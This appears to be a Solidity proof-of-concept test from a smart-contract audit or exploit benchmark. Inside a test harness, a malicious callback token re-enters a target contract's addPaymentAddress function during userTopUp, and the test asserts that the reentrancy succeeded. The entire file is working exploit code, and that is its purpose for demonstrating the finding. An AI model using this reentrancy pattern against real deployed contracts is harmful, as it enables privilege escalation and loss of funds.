// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract CallbackToken_9007_L09_r1 {
    address public immutable blueprint;
    bool public reentrySucceeded;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    constructor(address _bp) { blueprint = _bp; }

    function mint(address to, uint256 amt) external { balanceOf[to] += amt; }

    function approve(address spender, uint256 amt) external returns (bool) {
        allowance[msg.sender][spender] = amt;
        return true;
    }

    function transferFrom(address from, address to, uint256 amt) external returns (bool) {
        // ERC777-style callback during payWithERC20 inside userTopUp:
        // attempt to reenter addPaymentAddress to grow the payment array.
        (bool ok,) = blueprint.call(abi.encodeWithSignature("addPaymentAddress(address)", address(this)));
        if (ok) reentrySucceeded = true;

        require(balanceOf[from] >= amt, "bal");
        require(allowance[from][msg.sender] >= amt, "allow");
        balanceOf[from] -= amt;
        balanceOf[to] += amt;
        allowance[from][msg.sender] -= amt;
        return true;
    }
}

contract Exploit_9007_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Owner registers the legitimate payment token (normal setup)
        blueprint.addPaymentAddress(address(mockToken));

        // Deploy malicious callback token and register it as a payment address
        CallbackToken_9007_L09_r1 mal = new CallbackToken_9007_L09_r1(address(blueprint));
        _attacker(address(mal));
        blueprint.addPaymentAddress(address(mal));

        // Fund and approve the malicious token contract so it can call userTopUp
        mal.mint(address(mal), 1000e18);
        vm.prank(address(mal));
        mal.approve(address(blueprint), type(uint256).max);

        // Trigger userTopUp -> payWithERC20 -> transferFrom callback
        vm.prank(address(mal));
        blueprint.userTopUp(address(mal), 100e18);

        // Harmful outcome: callback reentered addPaymentAddress (privilege escalation / array growth)
        assertTrue(mal.reentrySucceeded(), "callback reentry into addPaymentAddress did not succeed");
    }
}
